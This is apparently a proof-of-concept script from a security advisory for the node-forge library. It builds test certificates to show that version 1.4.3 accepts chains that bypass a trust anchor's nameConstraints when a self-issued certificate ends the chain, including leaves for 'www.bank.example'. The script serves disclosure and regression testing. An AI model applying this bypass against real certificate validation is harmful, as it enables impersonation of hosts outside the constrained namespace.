// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-m29p-c7xq-xwj3
//
// Bhabani Sankar Das (@007bsd)
//
// Regression tests: tests/unit/x509.js ("should apply constraints of a
// trust anchor to self-issued certificates").
//
// Run: node tests/pocs/ghsa-m29p-c7xq-xwj3.js [dir to write PEMs to]

// node-forge 1.4.3: trust-anchor nameConstraints are not applied when the
// last certificate of the presented chain is self-issued but is not the anchor.
'use strict';
const crypto = require('crypto');
const forge = require('../..');
const pki = forge.pki, asn1 = forge.asn1;

function keypair() {
  const {privateKey} = crypto.generateKeyPairSync('rsa', {modulusLength: 2048});
  const priv = pki.privateKeyFromPem(privateKey.export({type: 'pkcs1', format: 'pem'}));
  return {priv, pub: pki.setRsaPublicKey(priv.n, priv.e)};
}
let serial = 1;
function issue(subject, issuer, pub, signKey, ext) {
  const c = pki.createCertificate();
  c.publicKey = pub;
  c.serialNumber = '0' + (serial++);
  c.validity.notBefore = new Date(Date.now() - 3600e3);
  c.validity.notAfter = new Date(Date.now() + 365 * 86400e3);
  c.setSubject(subject);
  c.setIssuer(issuer);
  c.setExtensions(ext);
  c.sign(signKey, forge.md.sha256.create());
  return pki.certificateFromPem(pki.certificateToPem(c));
}
// critical nameConstraints: permitted dNSName "good.example"
const nc = {id: '2.5.29.30', critical: true, value:
  asn1.create(asn1.Class.UNIVERSAL, asn1.Type.SEQUENCE, true, [
    asn1.create(asn1.Class.CONTEXT_SPECIFIC, 0, true, [
      asn1.create(asn1.Class.UNIVERSAL, asn1.Type.SEQUENCE, true, [
        asn1.create(asn1.Class.CONTEXT_SPECIFIC, 2, false, 'good.example')])])])};
const ca = [{name: 'basicConstraints', critical: true, cA: true},
  {name: 'keyUsage', critical: true, keyCertSign: true, cRLSign: true}];
const leafExt = host => [{name: 'subjectAltName', altNames: [{type: 2, value: host}]},
  {name: 'extKeyUsage', serverAuth: true}];

const anchorDn = [{name: 'organizationName', value: 'Good Example'},
  {name: 'commonName', value: 'Constrained Root'}];
const rk = keypair(), rk2 = keypair(), lk = keypair();

// R: constrained trust anchor (the only certificate in the CA store)
const R = issue(anchorDn, anchorDn, rk.pub, rk.priv, ca.concat([nc]));
// R2: self-issued CA certificate for a new key of R, signed by R
// (key rollover "NewWithOld"), no nameConstraints
const R2 = issue(anchorDn, anchorDn, rk2.pub, rk.priv, ca);
const leafViaR2 = issue([{name: 'commonName', value: 'www.bank.example'}],
  anchorDn, lk.pub, rk2.priv, leafExt('www.bank.example'));
const leafViaR = issue([{name: 'commonName', value: 'www.bank.example'}],
  anchorDn, lk.pub, rk.priv, leafExt('www.bank.example'));
// leaf signed by R whose subject DN equals R's DN (so it is self-issued)
const leafAnchorDn = issue(anchorDn, anchorDn, lk.pub, rk.priv,
  leafExt('www.bank.example'));

const caStore = pki.createCaStore([R]);
function run(label, chain) {
  let res;
  try { pki.verifyCertificateChain(caStore, chain); res = 'ACCEPT'; }
  catch(e) { res = 'REJECT (' + e.message + ')'; }
  console.log(label.padEnd(52) + res);
}
console.log('node-forge', require('../../package.json').version,
  '- CA store: R, nameConstraints permitted dNSName good.example');
run('[leaf www.bank.example signed by R]', [leafViaR]);
run('[leaf www.bank.example, R2, R]', [leafViaR2, R2, R]);
run('[leaf www.bank.example, R2]', [leafViaR2, R2]);
run('[leaf www.bank.example with subject DN = R DN]', [leafAnchorDn]);

// optional: write the certificates as PEM for cross-checking (node poc.js <dir>)
if(process.argv[2]) {
  const fs = require('fs'), path = require('path');
  fs.mkdirSync(process.argv[2], {recursive: true});
  for(const [n, c] of Object.entries({R, R2, leafViaR2, leafAnchorDn})) {
    fs.writeFileSync(path.join(process.argv[2], n + '.pem'), pki.certificateToPem(c));
  }
}
